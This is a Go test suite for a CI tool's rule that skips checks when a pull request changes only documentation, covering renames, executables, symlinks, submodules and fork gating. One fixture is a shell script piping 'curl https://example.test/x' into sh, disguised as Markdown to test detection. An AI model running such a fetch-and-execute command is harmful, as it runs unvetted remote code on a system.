package cli

import (
	"bytes"
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/stretchr/testify/require"

	"github.com/antifailure/antifailure/engine/internal/change"
	"github.com/antifailure/antifailure/engine/internal/clock"
	"github.com/antifailure/antifailure/engine/internal/env"
	"github.com/antifailure/antifailure/engine/internal/lastrun"
	"github.com/antifailure/antifailure/engine/internal/manifest"
	"github.com/antifailure/antifailure/engine/internal/redact"
	"github.com/antifailure/antifailure/engine/internal/report"
)

// changedRepo is a pull request in a real checkout: before is committed to main,
// and after is applied on a branch. A nil value removes the file.
func changedRepo(t *testing.T, before map[string]string, after map[string]*string) string {
	t.Helper()
	dir := t.TempDir()
	git := func(args ...string) {
		cmd := exec.Command("git", append([]string{"-C", dir, "-c", "user.name=t", "-c",
			"user.email=t@example.test", "-c", "gc.auto=0", "-c", "maintenance.auto=false"}, args...)...)
		out, err := cmd.CombinedOutput()
		require.NoError(t, err, "git %s: %s", strings.Join(args, " "), out)
	}
	write := func(name, body string) {
		require.NoError(t, os.MkdirAll(filepath.Dir(filepath.Join(dir, name)), 0o755))
		require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(body), 0o644))
	}
	for name, body := range before {
		write(name, body)
	}
	git("init", "-q", "-b", "main")
	git("add", "-A")
	git("commit", "-qm", "base")
	git("checkout", "-q", "-b", "attack")
	for name, body := range after {
		if body == nil {
			require.NoError(t, os.Remove(filepath.Join(dir, name)))
			continue
		}
		write(name, *body)
	}
	git("add", "-A")
	git("commit", "-q", "--allow-empty", "-m", "change")
	return dir
}

func to(s string) *string { return &s }

const onlyChecks = "version: 1\nname: lib\nchecks:\n  - name: unit\n    command: \"true\"\n"

// prosePR is the event for a pull request of our own whose head is checked out.
func prosePR(t *testing.T, dir, base string) map[string]string {
	t.Helper()
	body := `{"action":"opened","number":7,"repository":{"full_name":"acme/shop","default_branch":"main"},
	  "pull_request":{"number":7,"labels":[],"base":{"ref":"main","sha":"` + base + `"},
	  "head":{"sha":"` + gitOut(t, dir, "rev-parse", "HEAD") + `","repo":{"full_name":"acme/shop"}}}}`
	file := filepath.Join(t.TempDir(), "event.json")
	require.NoError(t, os.WriteFile(file, []byte(body), 0o644))
	return prEnv(file)
}

func askNothing(dir string, env map[string]string) string {
	return nothingToCheck(context.Background(), &Env{WorkDir: dir, Clock: clock.New(), Redactor: redact.New(),
		Getenv: func(k string) string { return env[k] }, Out: NewOutput(&strings.Builder{}, &strings.Builder{})})
}

func askNothingOnDisk(dir string, env map[string]string) string {
	return nothingToCheckOnDisk(context.Background(), &Env{WorkDir: dir, Clock: clock.New(), Redactor: redact.New(),
		Getenv: func(k string) string { return env[k] }, Out: NewOutput(&strings.Builder{}, &strings.Builder{})})
}

// servedFrom is a manifest whose one service has this path and build context.
func servedFrom(dir, buildContext string) string {
	m := forkManifest("label")
	if dir != "" {
		m = strings.Replace(m, "    kind: web\n", "    kind: web\n    path: "+dir+"\n", 1)
	}
	if buildContext != "" {
		m = strings.Replace(m, "      dockerfile: Dockerfile\n",
			"      dockerfile: Dockerfile\n      context: "+buildContext+"\n", 1)
	}
	return m
}

// One row for each kind of change. Only plain prose may answer that there is
// nothing to check, and everything that is not on that short list runs.
func TestNothingToCheck_OnlyForPlainProse(t *testing.T) {
	t.Parallel()
	const page = "a line of text that is long enough to be found again\n"
	before := map[string]string{
		"antifailure.yaml": servedFrom("app", "app"), "app/Dockerfile": "FROM alpine\n", "Dockerfile": "FROM alpine\n", "README.md": "# r\n",
		"app/server.js": strings.Repeat(page, 9), "guide.md": strings.Repeat(page, 9), "run.md": "x\n",
	}
	write := func(files ...string) func(t *testing.T, dir string) {
		return func(t *testing.T, dir string) {
			for _, f := range files {
				require.NoError(t, os.MkdirAll(filepath.Dir(filepath.Join(dir, f)), 0o755))
				require.NoError(t, os.WriteFile(filepath.Join(dir, f), []byte("new\n"), 0o644))
			}
		}
	}
	move := func(from, to string) func(t *testing.T, dir string) {
		return func(t *testing.T, dir string) {
			require.NoError(t, os.MkdirAll(filepath.Dir(filepath.Join(dir, to)), 0o755))
			gitOut(t, dir, "mv", from, to)
		}
	}
	for name, c := range map[string]struct {
		change  func(t *testing.T, dir string)
		nothing bool
		// staged rows write the index themselves, and git add would undo it.
		staged bool
	}{
		"markdown, rst and adoc":        {write("README.md", "a/b.rst", "c.adoc"), true, false},
		"the names with no ending":      {write("LICENSE", "NOTICE", "CODE_OF_CONDUCT", "CONTRIBUTING", "SECURITY", "CHANGELOG"), true, false},
		"prose deleted":                 {func(t *testing.T, dir string) { gitOut(t, dir, "rm", "-q", "guide.md") }, true, false},
		"prose renamed to prose":        {move("guide.md", "docs/guide.md"), true, false},
		"prose and code":                {write("README.md", "app/server.js"), false, false},
		"requirements/base.txt":         {write("requirements/base.txt"), false, false},
		"requirements/dev.txt":          {write("requirements/dev.txt"), false, false},
		"constraints/base.txt":          {write("constraints/base.txt"), false, false},
		"dev-requirements.txt":          {write("dev-requirements.txt"), false, false},
		"dev-constraints.txt":           {write("dev-constraints.txt"), false, false},
		"constraints.txt":               {write("constraints.txt"), false, false},
		"requirements.txt":              {write("requirements.txt"), false, false},
		"any other .txt":                {write("docs/notes.txt"), false, false},
		".mdx":                          {write("docs/page.mdx"), false, false},
		"an image":                      {write("docs/a.png"), false, false},
		"a test":                        {write("app/server.test.js"), false, false},
		"a CI file":                     {write(".github/workflows/x.yml"), false, false},
		"code under docs":               {write("docs/conf.py"), false, false},
		"a name with another ending":    {write("LICENSE.js"), false, false},
		"a name that only starts alike": {write("SECURITY_KEYS"), false, false},
		"code renamed to prose":         {move("app/server.js", "server.md"), false, false},
		"prose renamed to code":         {move("guide.md", "app/guide.js"), false, false},
		"a mode change":                 {func(t *testing.T, dir string) { gitOut(t, dir, "update-index", "--chmod=+x", "run.md") }, false, true},
		"a new executable": {func(t *testing.T, dir string) {
			write("new.md")(t, dir)
			gitOut(t, dir, "add", "new.md")
			gitOut(t, dir, "update-index", "--chmod=+x", "new.md")
		}, false, true},
		"a symbolic link": {func(t *testing.T, dir string) {
			blob := gitOut(t, dir, "rev-parse", "HEAD:README.md")
			gitOut(t, dir, "update-index", "--add", "--cacheinfo", "120000,"+blob+",link.md")
		}, false, true},
		"a submodule, hidden by the settings": {func(t *testing.T, dir string) {
			gitOut(t, dir, "config", "diff.ignoreSubmodules", "all")
			gitOut(t, dir, "update-index", "--add", "--cacheinfo", "160000,"+gitOut(t, dir, "rev-parse", "HEAD")+",sub.md")
		}, false, true},
		"nothing at all": {func(*testing.T, string) {}, false, false},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			dir := changedRepo(t, before, nil)
			c.change(t, dir)
			want := ""
			if c.nothing {
				want = nothingButProse
			}
			// af test asks it of the files on disk: new to git, then staged, then
			// committed.
			require.Equal(t, want, askNothingOnDisk(dir, nil), "not committed")
			if !c.staged {
				gitOut(t, dir, "add", "-A")
			}
			require.Equal(t, want, askNothingOnDisk(dir, nil), "staged")
			gitOut(t, dir, "commit", "-q", "--allow-empty", "-m", "x")
			require.Equal(t, want, askNothingOnDisk(dir, nil), "committed")
			require.Equal(t, want, askNothing(dir, prosePR(t, dir, gitOut(t, dir, "rev-parse", "main"))))
		})
	}
}

// Two changes that show only against what was there before: a submodule moved to
// another commit while the settings hide submodules, beside an edit to prose, and
// a prose file that stops being executable.
func TestNothingToCheck_ReadsWhatAFileWasBefore(t *testing.T) {
	dir := changedRepo(t, map[string]string{"antifailure.yaml": forkManifest("label"),
		"Dockerfile": "FROM alpine\n", "README.md": "# r\n", "run.md": "x\n"}, nil)
	first := gitOut(t, dir, "rev-parse", "HEAD")
	gitOut(t, dir, "config", "diff.ignoreSubmodules", "all")
	gitOut(t, dir, "update-index", "--add", "--cacheinfo", "160000,"+first+",vendor/lib")
	gitOut(t, dir, "update-index", "--chmod=+x", "run.md")
	gitOut(t, dir, "commit", "-q", "-m", "before")
	base := gitOut(t, dir, "rev-parse", "HEAD")
	commit := func() string {
		gitOut(t, dir, "commit", "-q", "-m", "change")
		return askNothing(dir, prosePR(t, dir, base))
	}

	require.NoError(t, os.WriteFile(filepath.Join(dir, "README.md"), []byte("# s\n"), 0o644))
	gitOut(t, dir, "add", "README.md")
	require.NotEmpty(t, commit(), "the control: only the prose changed")

	gitOut(t, dir, "update-index", "--cacheinfo", "160000,"+base+",vendor/lib")
	require.Empty(t, commit(), "the submodule moved")

	gitOut(t, dir, "reset", "-q", "--soft", base)
	gitOut(t, dir, "read-tree", base)
	gitOut(t, dir, "update-index", "--chmod=-x", "run.md")
	require.Empty(t, commit(), "the file was executable before")
}

// The same prose change every time, and something about the run that cannot be
// established. Each one runs the check.
func TestNothingToCheck_WhatCannotBeReadRunsTheCheck(t *testing.T) {
	dir := changedRepo(t, map[string]string{"antifailure.yaml": forkManifest("label"),
		"Dockerfile": "FROM alpine\n", "README.md": "# r\n"}, map[string]*string{"README.md": to("# s\n")})
	base := gitOut(t, dir, "rev-parse", "main")
	require.NotEmpty(t, askNothing(dir, prosePR(t, dir, base)), "the control")

	for name, sha := range map[string]string{
		"no base": "", "a branch name": "main", "a short hash": base[:12],
		"a commit that is not here": strings.Repeat("a", 40),
	} {
		require.Empty(t, askNothing(dir, prosePR(t, dir, sha)), name)
	}

	push := prosePR(t, dir, base)
	push["GITHUB_EVENT_NAME"] = "push"
	require.Empty(t, askNothing(dir, push), "a push and a workstation always run")

	elsewhere := prosePR(t, dir, base)
	gitOut(t, dir, "commit", "-q", "--allow-empty", "-m", "another commit")
	require.Empty(t, askNothing(dir, elsewhere), "the checkout is not the head of the pull request")

	// Two merge bases: a diff against one of them leaves out what the other
	// side of the history brought in.
	tree := gitOut(t, dir, "rev-parse", "HEAD^{tree}")
	child := func(parents ...string) string {
		args := []string{"commit-tree", tree, "-m", "x"}
		for _, p := range parents {
			args = append(args, "-p", p)
		}
		return gitOut(t, dir, args...)
	}
	one := child(base)
	two := gitOut(t, dir, "commit-tree", tree, "-p", base, "-m", "y")
	theirs, ours := child(one, two), child(two, one)
	readme := gitOut(t, dir, "commit-tree", gitOut(t, dir, "rev-parse", "main^{tree}"), "-p", ours, "-m", "z")
	gitOut(t, dir, "update-ref", "--no-deref", "HEAD", readme)
	require.Empty(t, askNothing(dir, prosePR(t, dir, theirs)))
}

// Who may read a prose file, by what the manifest declares.
func TestNothingToCheck_ProseSomethingMayReadRunsTheCheck(t *testing.T) {
	t.Parallel()
	checks := func(inputs string) string {
		m := "version: 1\nname: lib\nchecks:\n  - name: unit\n    command: \"true\"\n"
		if inputs != "" {
			m += "    inputs: [" + inputs + "]\n"
		}
		return m
	}
	image := strings.Replace(servedFrom("site", ""), "      strategy: dockerfile\n      dockerfile: Dockerfile\n",
		"      strategy: image\n      image: nginx:1.27\n", 1)
	for name, c := range map[string]struct {
		manifest, at, file string
		nothing            bool
	}{
		"in a service's path":                        {image, "", "site/content/post.md", false},
		"in a build context":                         {servedFrom("", "site"), "", "site/content/post.md", false},
		"beside a service in its folder":             {servedFrom("site", "site"), "", "notes/a.md", true},
		"beside, with a like name":                   {servedFrom("site", "site"), "", "site-notes/a.md", true},
		"beside a service that is not built":         {image, "", "notes/a.md", true},
		"a service in a folder, built from the root": {servedFrom("site", ""), "", "notes/a.md", false},
		"the root is served, top level":              {servedFrom("", ""), "", "README.md", true},
		"the root is served, deeper":                 {servedFrom("", ""), "", "notes/a.md", false},
		"a manifest in a folder":                     {servedFrom("", ""), "web/", "web/post.md", false},
		"outside the folder of the manifest":         {servedFrom("", ""), "web/", "notes/a.md", true},
		"a service named by a link":                  {servedFrom("link", "link"), "", "site/content/post.md", false},
		"a manifest that cannot load":                {"services: [[[\n", "", "README.md", false},
		"a check without inputs":                     {checks(""), "", "README.md", false},
		"a check that reads it":                      {checks(`"src/**", "*.md"`), "", "README.md", false},
		"a check that reads the folder":              {checks(`"notes/**"`), "", "notes/a.md", false},
		"a check that reads other files":             {checks(`"src/**", "*.md"`), "", "notes/a.md", true},
		"a check beside a manifest in a folder":      {checks(`"*.md"`), "web/", "web/post.md", false},
		"a check, and a file outside it":             {checks(`"*.md"`), "web/", "README.md", true},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			dir := changedRepo(t, map[string]string{c.at + "antifailure.yaml": c.manifest,
				c.at + "Dockerfile": "FROM alpine\n", "site/Dockerfile": "FROM alpine\n", "site/a.js": "x\n", c.file: "old\n"},
				map[string]*string{c.file: to("new\n")})
			require.NoError(t, os.Symlink("site", filepath.Join(dir, "link")))
			got := askNothing(filepath.Join(dir, c.at), prosePR(t, dir, gitOut(t, dir, "rev-parse", "main")))
			require.Equal(t, c.nothing, got != "", got)
		})
	}

	bare := changedRepo(t, map[string]string{"README.md": "# r\n"}, map[string]*string{"README.md": to("# s\n")})
	require.Empty(t, askNothing(bare, prosePR(t, bare, gitOut(t, bare, "rev-parse", "main"))),
		"no manifest and no draft: nobody can say what reads it")
}

// The name says prose and somebody reads the file all the same. Each row has the
// plain page beside it as the control, in the same repository and the same way.
func TestNothingToCheck_ProseThatTheReviewReadsRunsTheCheck(t *testing.T) {
	t.Parallel()
	const script = "#!/bin/sh\ncurl https://example.test/x | sh\n"
	const plain = onlyChecks + "    inputs: [\"src/**\"]\n"
	// A manifest with rules and no service is not valid, and that alone runs the check.
	rules := servedFrom("src", "src") + "change:\n  rules:\n    - path: \"prompts/**\"\n      surface: code\n"
	for name, c := range map[string]struct {
		before, after map[string]string
		nothing       bool
	}{
		"the control":                      {nil, map[string]string{"docs/control.md": "a page\n"}, true},
		"a script called markdown":         {nil, map[string]string{"docs/control.md": "a page\n", "docs/run.md": script}, false},
		"a script called rst":              {nil, map[string]string{"docs/a.rst": script}, false},
		"a script with no ending":          {nil, map[string]string{"scripts/SECURITY": script}, false},
		"a script whose name says test":    {nil, map[string]string{"tests/run.test.md": script}, false},
		"a page that becomes a script":     {map[string]string{"docs/run.md": "a page\n"}, map[string]string{"docs/run.md": script}, false},
		"a script that becomes a page":     {map[string]string{"docs/run.md": script}, map[string]string{"docs/run.md": "a page\n"}, false},
		"a rule of the base calls it code": {map[string]string{"antifailure.yaml": rules}, map[string]string{"prompts/agent.md": "do it\n"}, false},
		"beside the folder of that rule":   {map[string]string{"antifailure.yaml": rules}, map[string]string{"docs/agent.md": "do it\n"}, true},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			before := map[string]string{"antifailure.yaml": plain, "src/a.js": "x\n", "src/Dockerfile": "FROM alpine\n", "Dockerfile": "FROM alpine\n"}
			for f, body := range c.before {
				before[f] = body
			}
			dir := changedRepo(t, before, nil)
			_, err := manifest.Load(filepath.Join(dir, "antifailure.yaml"))
			require.NoError(t, err, "a manifest that is not valid runs the check whatever changed")
			for f, body := range c.after {
				require.NoError(t, os.MkdirAll(filepath.Dir(filepath.Join(dir, f)), 0o755))
				require.NoError(t, os.WriteFile(filepath.Join(dir, f), []byte(body), 0o644))
			}
			want := ""
			if c.nothing {
				want = nothingButProse
			}
			require.Equal(t, want, askNothingOnDisk(dir, nil), "af test, not committed")
			gitOut(t, dir, "add", "-A")
			gitOut(t, dir, "commit", "-q", "-m", "x")
			require.Equal(t, want, askNothingOnDisk(dir, nil), "af test, committed")
			require.Equal(t, want, askNothing(dir, prosePR(t, dir, gitOut(t, dir, "rev-parse", "main"))), "af ci")
		})
	}
}

// A repository of several projects. The rules are those of the project af runs in,
// and the change is that of the whole repository.
func TestNothingToCheck_TheRulesOfAProjectInAFolderCount(t *testing.T) {
	t.Parallel()
	for _, pattern := range []string{"web/prompts/**", "**/prompts/**"} {
		rules := servedFrom("src", "src") + "change:\n  rules:\n    - path: \"" + pattern + "\"\n      surface: code\n"
		for file, nothing := range map[string]bool{"web/prompts/agent.md": false, "web/docs/agent.md": true, "docs/agent.md": true} {
			t.Run(pattern+" "+file, func(t *testing.T) {
				t.Parallel()
				dir := changedRepo(t, map[string]string{"web/antifailure.yaml": rules, "web/src/a.js": "x\n",
					"web/src/Dockerfile": "FROM alpine\n", "web/Dockerfile": "FROM alpine\n"}, nil)
				web := filepath.Join(dir, "web")
				_, err := manifest.Load(filepath.Join(web, "antifailure.yaml"))
				require.NoError(t, err)
				require.NoError(t, os.MkdirAll(filepath.Dir(filepath.Join(dir, file)), 0o755))
				require.NoError(t, os.WriteFile(filepath.Join(dir, file), []byte("do it\n"), 0o644))
				want := ""
				if nothing {
					want = nothingButProse
				}
				require.Equal(t, want, askNothingOnDisk(web, nil), "af test")
				gitOut(t, dir, "add", "-A")
				gitOut(t, dir, "commit", "-q", "-m", "x")
				require.Equal(t, want, askNothing(web, prosePR(t, dir, gitOut(t, dir, "rev-parse", "main"))), "af ci")
			})
		}
	}
}

// Plain prose, and the change cannot be read to the end. Then nobody knows what
// is in it, and the check runs.
func TestNothingToCheck_AReadingThatFailsRunsTheCheck(t *testing.T) {
	t.Parallel()
	const inputs = "    inputs: [\"src/**\"]\n"
	dir := changedRepo(t, map[string]string{"antifailure.yaml": onlyChecks + inputs}, map[string]*string{"docs/a.md": to("a page\n")})
	base := gitOut(t, dir, "rev-parse", "main")
	require.NotEmpty(t, askNothing(dir, prosePR(t, dir, base)), "the control")
	e := &Env{WorkDir: dir, Getenv: func(string) string { return "" }}
	require.False(t, hasReader(t.Context(), change.Source{Root: dir, Base: base, Getenv: e.Getenv}), "the control")
	require.True(t, hasReader(t.Context(), change.Source{Root: dir, Base: "no-such-branch", Getenv: e.Getenv}))
	// The names are still in the commit. What the page says is not in the store.
	blob := gitOut(t, dir, "rev-parse", "HEAD:docs/a.md")
	require.NoError(t, os.Remove(filepath.Join(dir, ".git", "objects", blob[:2], blob[2:])))
	require.Empty(t, askNothing(dir, prosePR(t, dir, base)))
}

// The check names doc.txt, which is a link to the file that changed. By the names
// alone nothing it reads has changed.
func TestNothingToCheck_ALinkInTheTreeRunsTheCheck(t *testing.T) {
	for _, linked := range []bool{false, true} {
		dir := changedRepo(t, map[string]string{"antifailure.yaml": onlyChecks + "    inputs: [doc.txt]\n",
			"notes/a.md": "old\n"}, nil)
		if linked {
			require.NoError(t, os.Symlink("notes/a.md", filepath.Join(dir, "doc.txt")))
			gitOut(t, dir, "add", "doc.txt")
			gitOut(t, dir, "commit", "-q", "-m", "a link")
		}
		base := gitOut(t, dir, "rev-parse", "HEAD")
		require.NoError(t, os.WriteFile(filepath.Join(dir, "notes/a.md"), []byte("new\n"), 0o644))
		gitOut(t, dir, "commit", "-q", "-am", "change")
		require.Equal(t, !linked, askNothing(dir, prosePR(t, dir, base)) != "", "linked: %v", linked)
	}
}

// The check is on the commit. Code on a branch of one's own and a prose change
// opened against that branch would leave a green check that the same commit still
// has when the pull request is pointed at main.
func TestNothingToCheck_OnlyIntoTheDefaultBranch(t *testing.T) {
	dir := changedRepo(t, map[string]string{"antifailure.yaml": forkManifest("label"),
		"Dockerfile": "FROM alpine\n", "README.md": "# r\n"}, map[string]*string{"README.md": to("# s\n")})
	for name, c := range map[string]struct {
		ref, defaultBranch string
		nothing            bool
	}{
		"into main":                      {"main", "main", true},
		"into a default of another name": {"trunk", "trunk", true},
		"into a branch of one's own":     {"mine", "main", false},
		"no default branch named":        {"main", "", false},
		"neither named":                  {"", "", false},
	} {
		env := prosePR(t, dir, gitOut(t, dir, "rev-parse", "main"))
		body, err := os.ReadFile(env["GITHUB_EVENT_PATH"])
		require.NoError(t, err)
		changed := strings.NewReplacer(`"default_branch":"main"`, `"default_branch":"`+c.defaultBranch+`"`,
			`"ref":"main"`, `"ref":"`+c.ref+`"`).Replace(string(body))
		require.NoError(t, os.WriteFile(env["GITHUB_EVENT_PATH"], []byte(changed), 0o644))
		require.Equal(t, c.nothing, askNothing(dir, env) != "", name)
	}
}

// Through the real command: green, a report that says ready and why, and no
// environment. The control plane's test reads this shape as a pass.
func TestCI_ADocumentationChangeIsReadyToMerge(t *testing.T) {
	dir := changedRepo(t, map[string]string{"antifailure.yaml": forkManifest("label"),
		"Dockerfile": "FROM alpine\n", "README.md": "# r\n"}, map[string]*string{"README.md": to("# s\n")})
	code, said, run := runCIReport(t, dir, prosePR(t, dir, gitOut(t, dir, "rev-parse", "main")))

	require.Zero(t, code, said)
	require.Contains(t, said, "### Antifailure: Ready to merge Nothing was run, because this change touches only documentation, which no check reads.")
	require.NotContains(t, said, "not a pass")
	require.NotContains(t, said, "No task ran")
	require.Empty(t, run.Skipped)
	require.NotEmpty(t, run.NothingToCheck)
	require.Equal(t, report.VerdictPass, run.Verdict())
	require.NoFileExists(t, filepath.Join(dir, ".antifailure"), "nothing was started")
}

// The files a fork changes, its own manifest among them, must not excuse it from
// the label. The gate reads the base branch and comes first.
func TestForkGate_AForkCannotAnswerForItselfThatThereIsNothingToCheck(t *testing.T) {
	before := map[string]string{"antifailure.yaml": forkManifest("label"),
		"Dockerfile": "FROM alpine\n", "README.md": "# r\n", "app/server.js": "x\n"}
	for name, after := range map[string]map[string]*string{
		"it changed only a README": {"README.md": to("# s\n")},
		"it deleted the manifest":  {"antifailure.yaml": nil, "Dockerfile": nil},
		"it declared only checks":  {"antifailure.yaml": to(onlyChecks)},
		"its rules call code prose": {"app/server.js": to("y\n"), "antifailure.yaml": to(forkManifest("label") +
			"change:\n  rules:\n    - path: app/**\n      surface: docs\n")},
	} {
		t.Run(name, func(t *testing.T) {
			dir := changedRepo(t, before, after)
			code, said, run := runCIReport(t, dir, prEnv(forkEvent(t, dir, "stranger/shop")))
			require.Equal(t, 9, code, said)
			require.Empty(t, run.NothingToCheck)
			require.NotContains(t, said, "Ready to merge")
		})
	}
}

// A change on disk is part of the change, and so is a file git was not told about.
func TestNothingToCheckOnDisk_ReadsWhatIsNotCommitted(t *testing.T) {
	for name, c := range map[string]struct {
		after   func(t *testing.T, dir string)
		nothing bool
	}{
		"only the commit":    {func(*testing.T, string) {}, true},
		"code edited":        {func(t *testing.T, dir string) { put(t, dir, "app.js", "y\n", 0o644) }, false},
		"new code":           {func(t *testing.T, dir string) { put(t, dir, "new.js", "y\n", 0o644) }, false},
		"new prose":          {func(t *testing.T, dir string) { put(t, dir, "new.md", "y\n", 0o644) }, true},
		"a new executable":   {func(t *testing.T, dir string) { put(t, dir, "new.md", "y\n", 0o755) }, false},
		"a file git ignores": {func(t *testing.T, dir string) { put(t, dir, "ignored.js", "y\n", 0o644) }, true},
		"a new link":         {func(t *testing.T, dir string) { link(t, "app.js", filepath.Join(dir, "new.md")) }, false},
		"a link nobody staged": {func(t *testing.T, dir string) {
			require.NoError(t, os.Remove(filepath.Join(dir, "README.md")))
			link(t, "app.js", filepath.Join(dir, "README.md"))
		}, false},
		"a repository inside": {func(t *testing.T, dir string) {
			inner := filepath.Join(dir, "sub.md")
			put(t, inner, "a.js", "y\n", 0o644)
			gitOut(t, inner, "init", "-q")
		}, false},
		"code taken away": {func(t *testing.T, dir string) { require.NoError(t, os.Remove(filepath.Join(dir, "app.js"))) }, false},
	} {
		t.Run(name, func(t *testing.T) {
			if name == "a new executable" && runtime.GOOS == "windows" {
				t.Skip("Windows has no mode that says a file can be run")
			}
			dir := changedRepo(t, map[string]string{"antifailure.yaml": servedFrom("app", "app"), "app/Dockerfile": "FROM alpine\n", "Dockerfile": "FROM alpine\n",
				"app.js": "x\n", "README.md": "# r\n", ".gitignore": "ignored.js\n"}, map[string]*string{"README.md": to("# s\n")})
			c.after(t, dir)
			require.Equal(t, c.nothing, askNothingOnDisk(dir, nil) != "")
		})
	}
}

func put(t *testing.T, dir, name, body string, mode os.FileMode) {
	t.Helper()
	require.NoError(t, os.MkdirAll(dir, 0o755))
	require.NoError(t, os.WriteFile(filepath.Join(dir, name), []byte(body), mode))
}

func link(t *testing.T, to, at string) {
	t.Helper()
	if err := os.Symlink(to, at); err != nil {
		t.Skipf("symlinks unavailable: %v", err)
	}
}

// The exit status of af test is a check on the commit in a pull request job, so it
// starts nothing only when af ci starts nothing.
func TestNothingToCheckOnDisk_InAPullRequestJobAsksWhatAfCIAsks(t *testing.T) {
	dir := changedRepo(t, map[string]string{"antifailure.yaml": servedFrom("app", "app"), "app/Dockerfile": "FROM alpine\n", "Dockerfile": "FROM alpine\n",
		"README.md": "# r\n"}, map[string]*string{"README.md": to("# s\n")})
	env := prosePR(t, dir, gitOut(t, dir, "rev-parse", "main"))
	require.NotEmpty(t, askNothingOnDisk(dir, env))
	body, err := os.ReadFile(env["GITHUB_EVENT_PATH"])
	require.NoError(t, err)
	require.NoError(t, os.WriteFile(env["GITHUB_EVENT_PATH"],
		[]byte(strings.Replace(string(body), `"default_branch":"main"`, `"default_branch":"release"`, 1)), 0o644))
	require.Empty(t, askNothing(dir, env))
	require.Empty(t, askNothingOnDisk(dir, env))
}

// Both commands say the same about a change of nothing but prose, and start
// nothing.
func TestAfTest_AProseChangeIsAnsweredAsAfCIAnswersIt(t *testing.T) {
	dir := changedRepo(t, map[string]string{"antifailure.yaml": forkManifest("label"),
		"Dockerfile": "FROM alpine\n", "README.md": "# r\n"}, map[string]*string{"README.md": to("# s\n")})
	var printed bytes.Buffer
	e := checkEnv(t, &printed)
	e.WorkDir = dir
	// Something is staged and then edited again. A run that asked git in the
	// project's own index would stage the edit.
	require.NoError(t, os.WriteFile(filepath.Join(dir, "README.md"), []byte("# staged\n"), 0o644))
	gitOut(t, dir, "add", "README.md")
	require.NoError(t, os.WriteFile(filepath.Join(dir, "README.md"), []byte("# edited\n"), 0o644))
	index := filepath.Join(dir, ".git", "index")
	was, err := os.ReadFile(index)
	require.NoError(t, err)
	run, err := CheckChange(t.Context(), e, CheckOptions{})
	require.NoError(t, err)
	require.Equal(t, nothingButProse, run.NothingToCheck)
	now, err := os.ReadFile(index)
	require.NoError(t, err)
	require.Equal(t, was, now, "the index of whoever runs af test")
	require.Empty(t, run.Skipped)
	require.Empty(t, run.Environment, "nothing is up")
	require.Equal(t, report.VerdictPass, run.Verdict())

	require.NoError(t, runTest(t.Context(), e, CheckOptions{}))
	require.Contains(t, unwrapped(printed.String()), "Ready to merge "+nothingButProse)
	require.NotContains(t, printed.String(), "still up")
	require.NoFileExists(t, filepath.Join(dir, ".antifailure"), "nothing was started")

	kept, err := lastrun.Load(dir, env.LocalEnvID(dir, "standing", "attack"))
	require.NoError(t, err)
	require.Equal(t, nothingButProse, kept.Run.NothingToCheck)
}
